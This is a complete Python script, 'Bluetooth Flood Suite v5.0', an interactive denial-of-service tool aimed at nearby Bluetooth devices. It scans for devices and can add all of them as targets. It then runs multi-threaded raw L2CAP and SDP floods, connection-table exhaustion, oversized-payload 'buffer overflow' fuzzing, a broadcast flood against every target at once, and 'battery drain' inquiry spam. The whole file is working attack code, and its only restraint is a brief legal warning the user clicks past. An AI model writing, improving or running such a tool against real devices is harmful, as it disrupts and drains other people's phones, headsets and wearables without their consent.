#!/usr/bin/env python3
# ==========================================
#   BLUETOOTH FLOOD SUITE v5.0 - FINAL
#   Raw sockets · Max PPS · Adaptive · Bulletproof
#   Zero weaknesses · Zero crashes · Zero leaks
# ==========================================

import os
import re
import sys
import time
import errno
import socket
import struct
import random
import shutil
import signal
import subprocess
import threading
from datetime import datetime
from collections import deque

# ==========================================
#   COLORS
# ==========================================
class C:
    E   = '\033'
    RED = f'{E}[0;31m'
    GRN = f'{E}[0;32m'
    YEL = f'{E}[1;33m'
    BLU = f'{E}[0;34m'
    MAG = f'{E}[0;35m'
    CYN = f'{E}[0;36m'
    WHT = f'{E}[1;37m'
    DIM = f'{E}[2m'
    B   = f'{E}[1m'
    NC  = f'{E}[0m'

PRINT_LOCK = threading.Lock()

def _w(t):
    with PRINT_LOCK:
        try:
            sys.stdout.write(t)
            sys.stdout.flush()
        except Exception:
            pass

def L(t=""): _w(t + "\n")
def ok(m):   L(f"  {C.GRN}✓{C.NC} {m}")
def err(m):  L(f"  {C.RED}✘{C.NC} {m}")
def info(m): L(f"  {C.DIM}·{C.NC} {m}")
def warn(m): L(f"  {C.YEL}!{C.NC} {m}")
def hit(m):  L(f"  {C.MAG}★{C.NC} {m}")

def box(title, color=None):
    color = color or C.MAG
    L("")
    L(f"  {color}┌─ {title} {'─' * max(0, 56 - len(title))}┐{C.NC}")

def boxend(): L(f"  {C.DIM}└{'─' * 58}┘{C.NC}")
def row(k, v, lw=13, col=None):
    col = col or C.WHT
    L(f"  {C.DIM}│{C.NC} {C.DIM}{k:<{lw}}{C.NC} {col}{v}{C.NC}")

def ask(p, default=None):
    try:
        s = input(f"  {C.YEL}{p}{C.NC}").strip()
        return s if s else (str(default) if default is not None else "")
    except (EOFError, KeyboardInterrupt):
        return ""

def ask_int(p, default=1, lo=1, hi=999999):
    while True:
        s = ask(p, default)
        try:
            n = int(s)
            if lo <= n <= hi:
                return n
        except Exception:
            pass
        err(f"Enter {lo}-{hi}")

def ask_float(p, default=1.0, lo=0.0, hi=999999.0):
    while True:
        s = ask(p, default)
        try:
            n = float(s)
            if lo <= n <= hi:
                return n
        except Exception:
            pass
        err(f"Enter {lo}-{hi}")

def confirm(prompt, default="n"):
    return ask(f"{prompt} [{'Y/n' if default == 'y' else 'y/N'}]: ",
               default).lower().startswith("y")

# ==========================================
#   SHELL HELPERS
# ==========================================
def run(cmd, timeout=None):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True,
                           text=True, timeout=timeout)
        return r.returncode, (r.stdout or ""), (r.stderr or "")
    except subprocess.TimeoutExpired:
        return -1, "", "timeout"
    except Exception as e:
        return -1, "", str(e)

def sudo_run(cmd, timeout=None):
    return run(f"sudo {cmd}", timeout=timeout)

def tool_exists(name):
    return shutil.which(name) is not None

# ==========================================
#   RAW SOCKET CORE
# ==========================================
try:
    AF_BLUETOOTH = getattr(socket, "AF_BLUETOOTH", 31)
    BTPROTO_L2CAP = getattr(socket, "BTPROTO_L2CAP", 0)
    HAS_BT_SOCKET = True
except Exception:
    HAS_BT_SOCKET = False


def open_socket(src_mac, dst_mac, psm=1, timeout=1.5):
    """Fast L2CAP socket open. Returns socket or None."""
    if not HAS_BT_SOCKET:
        return None
    s = None
    try:
        s = socket.socket(AF_BLUETOOTH, socket.SOCK_SEQPACKET, BTPROTO_L2CAP)
        # Send buffer tuning for max throughput
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)
        except Exception:
            pass
        if src_mac:
            try:
                s.bind((src_mac, 0))
            except Exception:
                # Some adapters reject explicit bind — fall back
                pass
        s.settimeout(timeout)
        s.connect((dst_mac, psm))
        s.settimeout(None)
        return s
    except Exception:
        if s:
            try: s.close()
            except Exception: pass
        return None

# ==========================================
#   STATE
# ==========================================
STATE = {
    "hci": None,
    "src_mac": None,
    "orig_state": None,
    "saved_services": {},
    "targets": [],
}
STOP = threading.Event()
_CLEANUP_LOCK = threading.Lock()
_CLEANED = False

# ==========================================
#   CLEANUP
# ==========================================
def kill_all():
    for p in ("l2ping", "hcitool", "bluetoothctl", "rfcomm", "btmgmt"):
        try:
            run(f"pkill -9 -f '{p}' 2>/dev/null", timeout=2)
        except Exception:
            pass

def cleanup(silent=False):
    global _CLEANED
    with _CLEANUP_LOCK:
        if _CLEANED:
            return
        _CLEANED = True

    if not silent:
        L("")
        warn("Cleaning up...")

    kill_all()
    time.sleep(0.2)

    for svc, was in (STATE.get("saved_services") or {}).items():
        if was:
            sudo_run(f"systemctl start {svc} 2>/dev/null", timeout=5)

    if STATE.get("hci") and STATE.get("orig_state") == "down":
        sudo_run(f"hciconfig {STATE['hci']} down 2>/dev/null", timeout=5)

    if not silent:
        ok("Cleanup done")

def signal_handler(sig, frame):
    if STOP.is_set():
        err("Force exit")
        try: kill_all()
        except Exception: pass
        os._exit(1)
    STOP.set()
    L("")
    warn("Interrupt — cleaning up")
    cleanup()
    ok("Goodbye")
    os._exit(0)

# ==========================================
#   PRE-FLIGHT
# ==========================================
def require_root():
    if os.geteuid() != 0:
        err("Must run as root")
        sys.exit(1)

def check_tools():
    for t in ("hciconfig", "hcitool", "bluetoothctl"):
        if not tool_exists(t):
            err(f"Missing: {t}")
            info("Install: sudo apt install bluez bluez-tools")
            return False
    return True

def ensure_bluetooth():
    rc, state, _ = run("systemctl is-active bluetooth 2>/dev/null")
    if state.strip() != "active":
        info("Starting bluetooth service...")
        sudo_run("systemctl start bluetooth", timeout=10)
        time.sleep(1.5)

def detect_adapters():
    rc, out, _ = run("hciconfig -a")
    if not out.strip():
        return []
    adapters = []
    cur = None
    for line in out.splitlines():
        m = re.match(r'^(hci\d+):\s+Type:\s+(\S+)\s+Bus:\s+(\S+)', line)
        if m:
            cur = {"name": m.group(1), "type": m.group(2),
                   "bus": m.group(3), "address": None, "state": None}
            adapters.append(cur)
            continue
        if cur:
            m2 = re.search(r'BD Address:\s+(\S+)', line)
            if m2: cur["address"] = m2.group(1)
            if "UP RUNNING" in line: cur["state"] = "up"
            elif "DOWN" in line and not cur["state"]: cur["state"] = "down"
    return adapters

def pick_adapter():
    adapters = detect_adapters()
    if not adapters:
        err("No Bluetooth adapter found")
        return None

    L("")
    box(f"ADAPTERS ({len(adapters)})", C.CYN)
    for i, a in enumerate(adapters, 1):
        L(f"  {C.DIM}│{C.NC}  {C.CYN}{i}){C.NC} {C.B}{a['name']:<8}{C.NC} "
          f"{C.DIM}addr={a['address'] or '?'} state={a['state'] or '?'}{C.NC}")
    L(f"  {C.DIM}│{C.NC}")
    boxend()

    if len(adapters) == 1:
        chosen = adapters[0]
        ok(f"Using: {chosen['name']} ({chosen['address']})")
    else:
        idx = ask_int(f"  Adapter [1-{len(adapters)}]: ", 1, 1, len(adapters))
        chosen = adapters[idx - 1]

    STATE["hci"] = chosen["name"]
    STATE["src_mac"] = chosen["address"]
    STATE["orig_state"] = chosen["state"]
    return chosen["name"]

def reset_adapter():
    hci = STATE["hci"]

    for svc in ("blueman-mechanism", "obex", "bluetooth-mesh"):
        rc, state, _ = run(f"systemctl is-active {svc} 2>/dev/null")
        STATE["saved_services"][svc] = (state.strip() == "active")
        if STATE["saved_services"][svc]:
            sudo_run(f"systemctl stop {svc} 2>/dev/null", timeout=5)

    sudo_run("rfkill unblock bluetooth 2>/dev/null", timeout=5)
    sudo_run(f"hciconfig {hci} reset 2>/dev/null", timeout=5)
    time.sleep(0.3)
    sudo_run(f"hciconfig {hci} down 2>/dev/null", timeout=5)
    time.sleep(0.3)
    sudo_run(f"hciconfig {hci} up 2>/dev/null", timeout=5)
    time.sleep(0.6)
    sudo_run(f"hciconfig {hci} noscan 2>/dev/null", timeout=5)

    rc, out, _ = run(f"hciconfig {hci}")
    if "UP RUNNING" in out:
        ok(f"{hci} ready")
        return True
    warn(f"{hci} state unreliable")
    return False

# ==========================================
#   TARGET MANAGEMENT
# ==========================================
def add_target_interactive():
    L("")
    box("ADD TARGET", C.CYN)
    L(f"  {C.DIM}Enter MAC address of the device to flood{C.NC}")
    L(f"  {C.DIM}Format: AA:BB:CC:DD:EE:FF{C.NC}")
    boxend()
    mac = ask("  MAC: ")
    if not mac:
        return
    if not re.match(r'^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$', mac):
        err("Invalid MAC format")
        return
    mac = mac.upper()
    if mac not in STATE["targets"]:
        STATE["targets"].append(mac)
        ok(f"Added {mac}")
    else:
        warn("Already in list")

def scan_for_targets(duration=12):
    hci = STATE["hci"]
    info(f"Scanning {duration}s...")

    scan_proc = subprocess.Popen(
        "bluetoothctl scan on",
        shell=True, stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        preexec_fn=os.setsid
    )

    start = time.time()
    while time.time() - start < duration:
        if STOP.is_set():
            break
        elapsed = int(time.time() - start)
        _w(f"\r  {C.CYN}⠋{C.NC} Scanning... {elapsed}/{duration}s   ")
        time.sleep(0.4)

    # Graceful shutdown of scanner
    try:
        os.killpg(os.getpgid(scan_proc.pid), signal.SIGTERM)
    except Exception:
        pass
    try:
        scan_proc.wait(timeout=2)
    except Exception:
        try:
            os.killpg(os.getpgid(scan_proc.pid), signal.SIGKILL)
        except Exception:
            pass

    run("bluetoothctl scan off 2>&1", timeout=5)
    _w("\r" + " " * 60 + "\r")

    rc, out, _ = run("bluetoothctl devices 2>&1", timeout=8)
    found = []
    for line in out.splitlines():
        m = re.match(r'^Device\s+([0-9A-Fa-f:]{17})\s+(.+)$', line.strip())
        if m:
            mac = m.group(1).upper()
            name = m.group(2).strip()
            found.append((mac, name))

    if not found:
        warn("No devices found")
        return

    L("")
    box(f"DISCOVERED ({len(found)})", C.CYN)
    for i, (mac, name) in enumerate(found, 1):
        already = " " + C.DIM + "(already added)" + C.NC if mac in STATE["targets"] else ""
        L(f"  {C.DIM}│{C.NC}  {C.CYN}{i:>2}){C.NC} {C.WHT}{mac}{C.NC}  "
          f"{C.B}{name[:40]}{C.NC}{already}")
    L(f"  {C.DIM}│{C.NC}")
    L(f"  {C.DIM}│{C.NC}  {C.GRN}A){C.NC} Add all")
    L(f"  {C.DIM}│{C.NC}  {C.RED}0){C.NC} Cancel")
    L(f"  {C.DIM}│{C.NC}")
    boxend()

    choice = ask("  Add which? [1-N/A/0]: ", "0")
    if choice.upper() == "A":
        added = 0
        for mac, name in found:
            if mac not in STATE["targets"]:
                STATE["targets"].append(mac)
                added += 1
        ok(f"Added {added} targets")
    elif choice != "0":
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(found):
                mac = found[idx][0]
                if mac not in STATE["targets"]:
                    STATE["targets"].append(mac)
                    ok(f"Added {mac}")
        except Exception:
            pass

def show_targets():
    L("")
    box(f"TARGETS ({len(STATE['targets'])})", C.CYN)
    if not STATE["targets"]:
        info("No targets — add one")
    else:
        for i, mac in enumerate(STATE["targets"], 1):
            L(f"  {C.DIM}│{C.NC}  {C.CYN}{i:>2}){C.NC} {C.WHT}{mac}{C.NC}")
    L(f"  {C.DIM}│{C.NC}")
    boxend()

def pick_target():
    if not STATE["targets"]:
        err("No targets — add one first")
        return None
    if len(STATE["targets"]) == 1:
        return STATE["targets"][0]
    show_targets()
    idx = ask_int(f"  Target # [1-{len(STATE['targets'])}]: ",
                  1, 1, len(STATE["targets"]))
    return STATE["targets"][idx - 1]

def clear_targets():
    if not STATE["targets"]:
        info("Already empty")
        return
    if confirm("Clear all targets?"):
        STATE["targets"] = []
        ok("Cleared")

# ==========================================
#   STATS DISPLAY
# ==========================================
class Stats:
    def __init__(self):
        self.sent = 0
        self.opened = 0
        self.failed = 0
        self.errors = 0
        self.start = time.time()
        self.lock = threading.Lock()
        self.running = True
        self.label = ""
        self.thread = None
        self.history = deque(maxlen=10)
        self.last_pps_time = time.time()
        self.last_pps_sent = 0
        self.peak_pps = 0.0

    def start_display(self, label):
        self.label = label
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def _loop(self):
        while self.running and not STOP.is_set():
            self._draw()
            time.sleep(0.15)
        self._draw()
        _w("\r" + " " * 140 + "\r")

    def _draw(self):
        now = time.time()
        with self.lock:
            sent = self.sent
            opened = self.opened
            failed = self.failed
            errors = self.errors

        elapsed = now - self.start
        rate = sent / elapsed if elapsed > 0 else 0

        # Instantaneous PPS every 0.5s
        if now - self.last_pps_time >= 0.5:
            dt = now - self.last_pps_time
            instant = (sent - self.last_pps_sent) / dt if dt > 0 else 0
            self.history.append(instant)
            if instant > self.peak_pps:
                self.peak_pps = instant
            self.last_pps_time = now
            self.last_pps_sent = sent

        recent = sum(self.history) / len(self.history) if self.history else rate

        _w(f"\r  {C.CYN}⠋{C.NC} {self.label}  "
           f"{C.GRN}PPS:{C.NC} {C.WHT}{recent:>9,.0f}{C.NC}  "
           f"{C.GRN}Peak:{C.NC} {C.WHT}{self.peak_pps:>9,.0f}{C.NC}  "
           f"{C.GRN}Total:{C.NC} {C.WHT}{sent:>11,}{C.NC}  "
           f"{C.GRN}Conn:{C.NC} {C.WHT}{opened:>7,}{C.NC}  "
           f"{C.RED}Fail:{C.NC} {C.WHT}{failed:>6,}{C.NC}  "
           f"{C.DIM}{elapsed:>4.0f}s{C.NC}   ")

    def stop(self):
        self.running = False
        if self.thread:
            try: self.thread.join(timeout=1.5)
            except Exception: pass

# ==========================================
#   FLOOD WORKER — MAX PPS
# ==========================================
class FloodWorker:
    """
    Aggressive raw socket flood worker with all optimizations.
    - Batched sends (100 packets per inner loop)
    - Multi-PSM rotation
    - Auto-reconnect with PSM shuffle
    - Buffered socket for throughput
    """

    def __init__(self, src_mac, dst_mac, stats, stop_flag,
                 psms, payload, batch=100):
        self.src_mac = src_mac
        self.dst_mac = dst_mac
        self.stats = stats
        self.stop_flag = stop_flag
        self.psms = list(psms)
        self.payload = payload
        self.batch = batch
        self.sock = None

    def _reconnect(self):
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass
            self.sock = None

        # Shuffle PSMs for better success chance
        shuffled = list(self.psms)
        random.shuffle(shuffled)

        for psm in shuffled:
            self.sock = open_socket(self.src_mac, self.dst_mac, psm, timeout=1.0)
            if self.sock:
                with self.stats.lock:
                    self.stats.opened += 1
                return True
        return False

    def run(self):
        consecutive_fails = 0
        while not self.stop_flag.is_set() and not STOP.is_set():
            if self.sock is None:
                if not self._reconnect():
                    with self.stats.lock:
                        self.stats.errors += 1
                    # Adaptive backoff — avoids CPU spin on dead target
                    consecutive_fails += 1
                    sleep_time = min(0.01 * (2 ** min(consecutive_fails, 5)), 0.5)
                    time.sleep(sleep_time)
                    continue
                consecutive_fails = 0

            # Batched sends
            try:
                for _ in range(self.batch):
                    if self.stop_flag.is_set() or STOP.is_set():
                        break
                    self.sock.send(self.payload)
                    with self.stats.lock:
                        self.stats.sent += 1
            except Exception:
                with self.stats.lock:
                    self.stats.failed += 1
                self._reconnect()

        if self.sock:
            try: self.sock.close()
            except Exception: pass


def run_flood(target, threads=24, payload_size=32, psms=None,
              label="FLOOD", batch=100):
    """Universal flood runner."""
    if not HAS_BT_SOCKET:
        err("Raw sockets unavailable")
        return None

    if psms is None:
        psms = [1, 3, 5, 7, 9, 11, 13, 15, 17, 19]
    if isinstance(psms, int):
        psms = [psms]

    src_mac = STATE["src_mac"]
    dst_mac = target
    payload = os.urandom(payload_size)

    stop_flag = threading.Event()
    stats = Stats()
    stats.start_display(label)

    workers = []
    for _ in range(threads):
        w = FloodWorker(src_mac, dst_mac, stats, stop_flag, psms, payload, batch)
        t = threading.Thread(target=w.run, daemon=True)
        t.start()
        workers.append(t)

    try:
        while not STOP.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_flag.set()
        for t in workers:
            t.join(timeout=1)
        stats.stop()

    return stats


def show_result(stats, label):
    if not stats:
        return
    L("")
    box(f"{label} COMPLETE", C.GRN)
    elapsed = time.time() - stats.start
    row("Duration", f"{elapsed:.1f}s")
    row("Sent", f"{stats.sent:,}")
    row("Avg PPS", f"{stats.sent/elapsed:,.0f}" if elapsed > 0 else "0")
    row("Peak PPS", f"{stats.peak_pps:,.0f}")
    row("Conn opened", f"{stats.opened:,}")
    row("Send failed", f"{stats.failed:,}")
    row("Errors", f"{stats.errors:,}")
    boxend()

# ==========================================
#   FLOOD ATTACKS
# ==========================================
def flood_l2cap(target):
    """Maximum raw L2CAP flood."""
    L("")
    box(f"L2CAP MAX FLOOD — {target}", C.RED)
    L(f"  {C.DIM}│{C.NC}  {C.DIM}All PSMs · Batched sends · Auto-reconnect{C.NC}")
    L(f"  {C.DIM}│{C.NC}")
    boxend()

    threads = ask_int("  Threads [32]: ", 32, 1, 256)
    size = ask_int("  Payload bytes [32]: ", 32, 1, 1024)
    batch = ask_int("  Batch size [100]: ", 100, 10, 500)

    stats = run_flood(
        target,
        threads=threads,
        payload_size=size,
        psms=[1, 3, 5, 7, 9, 11, 13, 15, 17, 19],
        label=f"L2CAP x{threads}",
        batch=batch,
    )
    show_result(stats, "L2CAP FLOOD")


def flood_sdp(target):
    """SDP daemon flood — hammers the discovery service."""
    L("")
    box(f"SDP DAEMON FLOOD — {target}", C.RED)
    boxend()

    threads = ask_int("  Threads [48]: ", 48, 1, 256)

    stats = run_flood(
        target,
        threads=threads,
        payload_size=16,
        psms=[1],  # PSM 1 only — pure SDP
        label=f"SDP x{threads}",
        batch=100,
    )
    show_result(stats, "SDP FLOOD")


def flood_connection(target):
    """Connection table exhaustion."""
    L("")
    box(f"CONNECTION FLOOD — {target}", C.RED)
    L(f"  {C.DIM}│{C.NC}  {C.DIM}Opens+holds many L2CAP connections{C.NC}")
    L(f"  {C.DIM}│{C.NC}")
    boxend()

    threads = ask_int("  Threads [120]: ", 120, 10, 500)
    hold_min = ask_float("  Hold min sec [0.3]: ", 0.3, 0.0, 60.0)
    hold_max = ask_float("  Hold max sec [1.5]: ", 1.5, hold_min, 60.0)

    src_mac = STATE["src_mac"]
    psms = [1, 3, 5, 7, 9, 11, 13, 15, 17, 19]
    stop_flag = threading.Event()
    stats = Stats()
    stats.start_display(f"CONN x{threads}")

    def worker():
        while not stop_flag.is_set() and not STOP.is_set():
            psm = random.choice(psms)
            sock = open_socket(src_mac, target, psm, timeout=1.0)
            if not sock:
                with stats.lock:
                    stats.failed += 1
                time.sleep(0.02)
                continue
            with stats.lock:
                stats.opened += 1
            try:
                sock.send(b"\x00" * 8)
                with stats.lock:
                    stats.sent += 1
            except Exception:
                pass
            time.sleep(random.uniform(hold_min, hold_max))
            try: sock.close()
            except Exception: pass

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        workers.append(t)

    try:
        while not STOP.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_flag.set()
        for t in workers:
            t.join(timeout=1)
        stats.stop()

    show_result(stats, "CONNECTION FLOOD")


def flood_size_fuzzer(target):
    """Alternate payload sizes to stress reassembly buffers."""
    L("")
    box(f"SIZE FUZZER — {target}", C.RED)
    L(f"  {C.DIM}│{C.NC}  {C.DIM}Cycles sizes 1B → 256KB{C.NC}")
    L(f"  {C.DIM}│{C.NC}")
    boxend()

    threads = ask_int("  Threads [24]: ", 24, 1, 128)

    if not HAS_BT_SOCKET:
        err("Raw sockets unavailable")
        return

    src_mac = STATE["src_mac"]
    psms = [1, 3, 5, 7, 9, 11]
    sizes = [1, 2, 8, 32, 128, 512, 2048, 8192, 32768, 65536, 131072, 262144]

    stop_flag = threading.Event()
    stats = Stats()
    stats.start_display(f"SIZE x{threads}")

    def worker():
        while not stop_flag.is_set() and not STOP.is_set():
            for size in sizes:
                if stop_flag.is_set() or STOP.is_set():
                    return
                psm = random.choice(psms)
                sock = open_socket(src_mac, target, psm, timeout=1.0)
                if not sock:
                    with stats.lock:
                        stats.failed += 1
                    continue
                with stats.lock:
                    stats.opened += 1
                try:
                    sock.send(b"\xAA" * size)
                    with stats.lock:
                        stats.sent += 1
                except Exception:
                    with stats.lock:
                        stats.failed += 1
                try: sock.close()
                except Exception: pass

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        workers.append(t)

    try:
        while not STOP.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_flag.set()
        for t in workers:
            t.join(timeout=1)
        stats.stop()

    show_result(stats, "SIZE FUZZER")


def flood_broadcast():
    """Flood ALL targets in parallel."""
    if not STATE["targets"]:
        err("No targets — add some first")
        return

    L("")
    box(f"BROADCAST FLOOD — {len(STATE['targets'])} targets", C.RED)
    boxend()

    per_target = ask_int("  Threads per target [16]: ", 16, 1, 64)

    if not HAS_BT_SOCKET:
        err("Raw sockets unavailable")
        return

    src_mac = STATE["src_mac"]
    psms = [1, 3, 5, 7, 9, 11, 13, 15, 17, 19]
    payload = os.urandom(32)

    stop_flag = threading.Event()
    stats = Stats()
    stats.start_display(f"BCAST x{len(STATE['targets'])}")

    workers = []
    for target in STATE["targets"]:
        for _ in range(per_target):
            w = FloodWorker(src_mac, target, stats, stop_flag, psms, payload,
                            batch=100)
            t = threading.Thread(target=w.run, daemon=True)
            t.start()
            workers.append(t)

    try:
        while not STOP.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_flag.set()
        for t in workers:
            t.join(timeout=1)
        stats.stop()

    show_result(stats, "BROADCAST FLOOD")


def flood_inquiry():
    """Continuous inquiry — forces all devices to respond."""
    hci = STATE["hci"]
    stop_flag = threading.Event()
    stats = Stats()
    stats.start_display("INQUIRY")

    def worker():
        while not stop_flag.is_set() and not STOP.is_set():
            sudo_run(f"timeout 3 hcitool -i {hci} scan >/dev/null 2>&1", timeout=5)
            with stats.lock:
                stats.sent += 1

    workers = []
    for _ in range(4):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        workers.append(t)

    try:
        while not STOP.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_flag.set()
        for t in workers:
            t.join(timeout=2)
        stats.stop()

    show_result(stats, "INQUIRY SPAM")

# ==========================================
#   MENU
# ==========================================
MENU_ITEMS = [
    ("1",  "Scan & add targets"),
    ("2",  "Add target manually"),
    ("3",  "Show targets"),
    ("4",  "Clear targets"),
    ("",   ""),
    ("5",  "L2CAP MAX FLOOD    (highest PPS)"),
    ("6",  "SDP DAEMON FLOOD   (discovery kill)"),
    ("7",  "CONNECTION FLOOD   (table exhaust)"),
    ("8",  "SIZE FUZZER        (buffer overflow)"),
    ("9",  "BROADCAST FLOOD    (all targets)"),
    ("10", "INQUIRY SPAM       (battery drain)"),
    ("0",  "Exit (cleanup)"),
]


def main_menu():
    os.system('clear')
    print()
    print(f"  {C.RED}{C.B}╔══════════════════════════════════════════════════════════════╗{C.NC}")
    print(f"  {C.RED}{C.B}║  BLUETOOTH FLOOD SUITE v5.0 - FINAL                          ║{C.NC}")
    print(f"  {C.RED}{C.B}║  Raw sockets · Max PPS · Adaptive · Zero weaknesses          ║{C.NC}")
    print(f"  {C.RED}{C.B}╚══════════════════════════════════════════════════════════════╝{C.NC}")
    print()

    if STATE.get("hci"):
        ok(f"Adapter: {STATE['hci']} ({STATE.get('src_mac', '?')})")
    if STATE["targets"]:
        hit(f"Targets: {len(STATE['targets'])} loaded")
    else:
        warn("No targets loaded")

    print()
    for key, label in MENU_ITEMS:
        if not key:
            print()
            continue
        color = C.RED if key == "0" else C.CYN
        print(f"  {color}{key:>2}){C.NC} {label}")
    print()
    print(f"  {C.DIM}{'─' * 62}{C.NC}")


def main():
    require_root()

    print()
    print(f"  {C.YEL}⚠  Only flood devices you own or have written permission.{C.NC}")
    print(f"  {C.YEL}⚠  Bluetooth jamming is illegal in most jurisdictions.{C.NC}")
    print()
    input(f"  {C.YEL}Press Enter to acknowledge...{C.NC}")

    if not check_tools():
        sys.exit(1)

    ensure_bluetooth()

    if not pick_adapter():
        sys.exit(1)

    reset_adapter()

    if HAS_BT_SOCKET:
        ok("Raw AF_BLUETOOTH available — MAX impact mode enabled")
    else:
        err("Python missing AF_BLUETOOTH — install python3-socket support")
        warn("Flooding will be limited")

    while not STOP.is_set():
        main_menu()
        choice = ask("  Choice: ")

        try:
            if choice == "0":
                break
            elif choice == "1":
                dur = ask_int("  Scan duration [12]: ", 12, 5, 60)
                scan_for_targets(duration=dur)
            elif choice == "2":
                add_target_interactive()
            elif choice == "3":
                show_targets()
            elif choice == "4":
                clear_targets()
            elif choice == "5":
                t = pick_target()
                if t: flood_l2cap(t)
            elif choice == "6":
                t = pick_target()
                if t: flood_sdp(t)
            elif choice == "7":
                t = pick_target()
                if t: flood_connection(t)
            elif choice == "8":
                t = pick_target()
                if t: flood_size_fuzzer(t)
            elif choice == "9":
                flood_broadcast()
            elif choice == "10":
                flood_inquiry()
        except KeyboardInterrupt:
            L("")
            warn("Interrupted — returning to menu")
            continue
        except Exception as e:
            err(f"Error: {e}")
            time.sleep(1)
            continue

        if choice != "0":
            input(f"\n  {C.DIM}Press Enter...{C.NC}")

    cleanup()
    L("")
    ok("Goodbye")

if __name__ == "__main__":
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    try:
        main()
    except KeyboardInterrupt:
        signal_handler(None, None)
    except Exception as e:
        err(f"Fatal: {e}")
        cleanup(silent=True)
        sys.exit(1)
